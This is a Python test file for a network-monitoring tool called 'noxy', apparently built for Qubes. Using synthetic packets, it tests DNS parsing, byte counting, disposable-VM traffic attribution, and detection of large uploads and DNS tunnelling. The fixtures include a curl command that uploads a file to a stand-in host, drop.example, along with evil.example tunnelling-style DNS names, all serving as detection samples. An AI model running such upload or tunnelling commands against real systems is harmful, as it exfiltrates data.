"""0.10.0 network release: bytes per connection, DNS answers, disposables (attribution, NAT copies, own verdict),
exfiltration and DNS tunnelling findings, URLs from command lines, the traffic tree. Synthetic packets only."""
import os
import struct
import time

import fixtures
from base import LabCase
from noxy import analysis, db, ingest, pcap, sessions, util

DVM = "10.138.9.209"          # a disposable using noxy as its net qube
NOXY = "10.137.0.20"          # noxy's own address (what NATed copies carry)
WEB = "93.184.215.14"
UPLOAD = "104.20.26.136"


def dns_response(name, addrs, txid=0x1234, rcode=0):
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    ans = b""
    for a in addrs:
        if ":" in a:
            import socket
            ans += struct.pack("!HHHIH", 0xC00C, 28, 1, 60, 16) + socket.inet_pton(socket.AF_INET6, a)
        else:
            ans += struct.pack("!HHHIH", 0xC00C, 1, 1, 60, 4) + bytes(int(x) for x in a.split("."))
    return struct.pack("!HHHHHH", txid, 0x8180 | rcode, 1, len(addrs), 0, 0) + q + struct.pack("!HH", 1, 1) + ans


def conversation(client, cport, server, sport, t, out_bytes, in_bytes, syn=True, chunk=1400):
    """A TCP connection: handshake (optional), data out in chunks, data back."""
    pk = []
    if syn:
        pk += [(t, fixtures.tcp(client, cport, server, sport, 1, 0x02)),
               (t + 0.01, fixtures.tcp(server, sport, client, cport, 1, 0x12)),
               (t + 0.02, fixtures.tcp(client, cport, server, sport, 2, 0x10))]
    seq, tt = 3, t + 0.03
    while out_bytes > 0:
        n = min(chunk, out_bytes)
        pk.append((tt, fixtures.tcp(client, cport, server, sport, seq, 0x18, b"x" * n)))
        seq, out_bytes, tt = seq + n, out_bytes - n, tt + 0.001
    while in_bytes > 0:
        n = min(chunk, in_bytes)
        pk.append((tt, fixtures.tcp(server, sport, client, cport, seq, 0x18, b"y" * n)))
        in_bytes, tt = in_bytes - n, tt + 0.001
    return pk


class ParserTests(LabCase):
    def test_dns_answers(self):
        self.assertEqual(pcap.parse_dns_answers(dns_response("thehackernews.com", ["104.16.1.1", "2606:4700::1"])),
                         ("thehackernews.com", ["104.16.1.1", "2606:4700::1"]))
        self.assertIsNone(pcap.parse_dns_answers(fixtures.dns_query("x.com")), "a query is not an answer")
        self.assertIsNone(pcap.parse_dns_answers(dns_response("x.com", ["1.2.3.4"], rcode=3)), "NXDOMAIN")
        loop = struct.pack("!HHHHHH", 1, 0x8180, 1, 1, 0, 0) + b"\xc0\x0c" + struct.pack("!HH", 1, 1)
        self.assertIsNone(pcap.parse_dns_answers(loop), "a pointer loop is refused")
        self.assertIsNone(pcap.parse_dns_answers(b"\x00" * 5))

    def test_bytes_per_connection(self):
        t = time.time() - 100
        pk = conversation(NOXY, 40000, WEB, 443, t, 3000, 500)
        pk += conversation(NOXY, 40001, WEB, 443, t + 5, 100, 50, syn=False)                      # started earlier
        pk += [(t + 6, fixtures.udp(NOXY, 51000, WEB, 4444, b"z" * 100)),
               (t + 7, fixtures.udp(WEB, 4444, NOXY, 51000, b"z" * 10))]
        pk += conversation("127.0.0.1", 50000, "127.0.0.1", 9999, t + 8, 100, 100)                # loopback: ignored
        f = self.tmp / "p.pcap"
        pcap.write_pcap(f, pk)
        r = pcap.parse_file(f)
        flows = {(x["proto"], x["sport"]): x for x in r["flow"]}
        a = flows[("tcp", 40000)]
        self.assertEqual((a["src"], a["dst"], a["dport"], a["method"]), (NOXY, WEB, 443, "syn"))
        self.assertEqual(a["bytes_out"], 2 * 40 + 1440 + 1440 + 240, "IP lengths from the client: SYN, ACK, data")
        self.assertEqual(a["bytes_in"], 40 + 540)
        b = flows[("tcp", 40001)]
        self.assertEqual((b["src"], b["dst"], b["method"]), (NOXY, WEB, "ports"), "port 443 is the server")
        u = flows[("udp", 51000)]
        self.assertEqual((u["bytes_out"], u["bytes_in"]), (128, 38))
        self.assertFalse([x for x in r["flow"] if x["src"].startswith("127.")])


class DisposableCase(LabCase):
    def setUp(self):
        super().setUp()
        os.environ["NOXY_PROFILE"] = "qubes"
        self.con = db.connect()
        self.sid = sessions.start(self.con, "dvm", at=self.t0 - 60)

    def tearDown(self):
        self.con.close()
        super().tearDown()

    def capture(self, packets):
        util.PCAP_DIR.mkdir(parents=True, exist_ok=True)
        name = "lab-%s.pcap" % time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(self.t0))
        pcap.write_pcap(util.PCAP_DIR / name, sorted(packets, key=lambda p: p[0]))
        ingest.ingest_pcap(self.con, sessions.get(self.con, self.sid))
        self.con.commit()
        return analysis.network(self.con, self.sid)

    def lab_traffic(self):
        t = self.t0
        pk = []
        # the disposable looks up and fetches a page; noxy forwards it, so each packet is seen twice
        for src in (DVM, NOXY):
            pk.append((t, fixtures.udp(src, 53001, "10.139.1.1", 53, fixtures.dns_query("thehackernews.com"))))
            pk.append((t + 0.05, fixtures.udp("10.139.1.1", 53, src, 53001, dns_response("thehackernews.com", [WEB]))))
            pk += conversation(src, 50000, WEB, 443, t + 0.1, 2000, 60000)
        # noxy itself uploads a lot
        pk.append((t + 10, fixtures.udp(NOXY, 53002, "10.139.1.1", 53, fixtures.dns_query("drop.example"))))
        pk.append((t + 10.05, fixtures.udp("10.139.1.1", 53, NOXY, 53002, dns_response("drop.example", [UPLOAD]))))
        pk += conversation(NOXY, 41000, UPLOAD, 443, t + 11, 1_500_000, 4000, chunk=1460)
        return pk


class DisposableTests(DisposableCase):
    def test_copies_dropped_and_labelled(self):
        n = self.capture(self.lab_traffic())
        dvm = [c for c in n["connections"] if c["origin"] == f"disposable {DVM}"]
        self.assertEqual(len(dvm), 1, "the NATed copy is gone")
        self.assertEqual(dvm[0]["name"], "thehackernews.com", "named from the DNS answer")
        self.assertEqual(len([c for c in n["connections"] if c["dst"] == WEB]), 1)
        dns = [d for d in n["dns"] if d["name"] == "thehackernews.com"]
        self.assertEqual([(d["origin"], d["count"]) for d in dns], [(f"disposable {DVM}", 1)])
        self.assertEqual(dns[0]["answers"], [WEB])
        self.assertEqual(n["disposables"], [f"disposable {DVM}"])
        self.assertTrue(n["bytes"])

    def test_large_upload_and_own_verdict(self):
        n = self.capture(self.lab_traffic())
        up = [f for f in n["findings"] if f["what"].startswith("large upload")]
        self.assertEqual(len(up), 1)
        self.assertEqual((up[0]["sev"], up[0]["origin"]), ("high", "noxy"))
        self.assertIn("drop.example", up[0]["evidence"])
        flow = next(f for f in n["flows"] if f["dst"] == UPLOAD)
        self.assertGreater(flow["bytes_out"], 1_500_000)
        x = {"findings": [], "coverage": {"state": "ok", "text": ""}, "counts": {"events": 10}}
        self.assertEqual(analysis.overall_verdict(x, n)["level"], "suspicious")
        n2 = dict(n, findings=[dict(f, origin=f"disposable {DVM}") for f in n["findings"]])
        self.assertEqual(analysis.overall_verdict(x, n2)["level"], "clean", "disposable traffic is not noxy's")

    def test_plain_profile_has_no_disposables(self):
        os.environ["NOXY_PROFILE"] = "plain"
        n = self.capture(self.lab_traffic())
        self.assertEqual(n["disposables"], [])
        self.assertEqual(len([c for c in n["connections"] if c["dst"] == WEB]), 2, "no de-dup without Qubes")

    def test_old_captures_are_read_again(self):
        self.capture(self.lab_traffic())
        info = ingest._get_info(self.con, self.sid, "pcap")
        for v in info["files"].values():
            v.pop("v", None)                                       # as parsed by 0.9 and older
        ingest._set_info(self.con, self.sid, "pcap", info)
        self.con.execute("DELETE FROM net WHERE session_id=? AND kind='flow'", (self.sid,))
        self.con.commit()
        ingest.ingest_pcap(self.con, sessions.get(self.con, self.sid))
        self.assertTrue(self.con.execute("SELECT COUNT(*) FROM net WHERE session_id=? AND kind='flow'", (self.sid,)).fetchone()[0])


class FindingTests(LabCase):
    def test_lopsided_flow(self):
        os.environ["NOXY_PROFILE"] = "qubes"
        con = db.connect()
        sid = sessions.start(con, "x", at=self.t0 - 60)
        name = "lab-%s.pcap" % time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(self.t0))
        util.PCAP_DIR.mkdir(parents=True, exist_ok=True)
        pcap.write_pcap(util.PCAP_DIR / name, conversation(NOXY, 42000, UPLOAD, 443, self.t0, 300_000, 2000))
        ingest.ingest_pcap(con, sessions.get(con, sid))
        con.commit()
        n = analysis.network(con, sid)
        self.assertTrue(any(f["what"] == "more sent than received (upload?)" for f in n["findings"]))
        con.close()

    def test_dns_tunnel(self):
        rows = [{"name": f"{'a' * 50}.t.evil.example", "benign": False, "origin": "noxy", "ts": 1}]
        rows += [{"name": f"q{i}.data.evil.example", "benign": False, "origin": "noxy", "ts": 2 + i} for i in range(35)]
        rows += [{"name": f"x{i}.ubuntu.com", "benign": True, "origin": "noxy", "ts": 1} for i in range(40)]
        out = analysis.dns_tunnel_findings(rows)
        whats = sorted(f["what"] for f in out)
        self.assertEqual(len(out), 2)
        self.assertTrue(whats[0].startswith("36 unique names under evil.example"))
        self.assertTrue(whats[1].startswith("long DNS label under evil.example"))
        self.assertEqual(analysis._base_domain("a.b.example.co.uk"), "example.co.uk")


class TreeAndUrlTests(DisposableCase):
    def test_command_urls(self):
        x = {"processes": [
            {"pid": 1, "ts": 1, "iso": "", "name": "curl", "cmdline": "curl -s 'https://evil.example/a?b=1&c=2' -o x",
             "noise": None, "sev": "info", "user": "user", "context": "terminal"},
            {"pid": 2, "ts": 2, "iso": "", "name": "python3", "cmdline": "python3 x.py https://ubuntu.com/x",
             "noise": None, "sev": "medium"},
            {"pid": 3, "ts": 3, "iso": "", "name": "bash", "cmdline": "bash /etc/xen/scripts/vif http://x.example",
             "noise": "qubes", "sev": "info"}]}
        urls = analysis.command_urls(x)
        self.assertEqual([u["url"] for u in urls], ["https://evil.example/a?b=1&c=2", "https://ubuntu.com/x"])
        self.assertEqual(urls[0]["host"], "evil.example")
        self.assertTrue(urls[1]["benign"])

    def test_tree_roots(self):
        n = self.capture(self.lab_traffic())
        x = {"processes": [
            {"pid": 900, "ts": self.t0 - 3, "name": "sh", "cmdline": "/bin/sh -- /usr/bin/qvm-open-in-dvm https://thehackernews.com",
             "noise": None, "sev": "info", "context": "terminal"},
            {"pid": 950, "ts": self.t0 + 10.5, "name": "curl", "cmdline": "curl -T big https://drop.example/up",
             "noise": None, "sev": "info", "context": "terminal"}],
            "connections": [{"pid": 950, "name": "curl", "ip": UPLOAD, "port": 443, "ts": self.t0 + 11, "last": self.t0 + 11,
                             "public": True, "noise": None, "user": "user", "count": 1}]}
        tree = analysis.traffic_tree(n, x)
        kinds = [r["kind"] for r in tree]
        self.assertEqual(kinds, ["disposable", "process"])
        dvm = tree[0]
        self.assertEqual(dvm["label"], "https://thehackernews.com", "rooted at the URL it was opened with")
        self.assertEqual([c["name"] for c in dvm["children"]], ["thehackernews.com"])
        self.assertGreater(dvm["children"][0]["bytes_in"], 60000)
        proc = tree[1]
        self.assertEqual(proc["label"], "curl (pid 950)")
        self.assertEqual(proc["children"][0]["name"], "drop.example")
        self.assertGreater(proc["bytes_out"], 1_500_000)
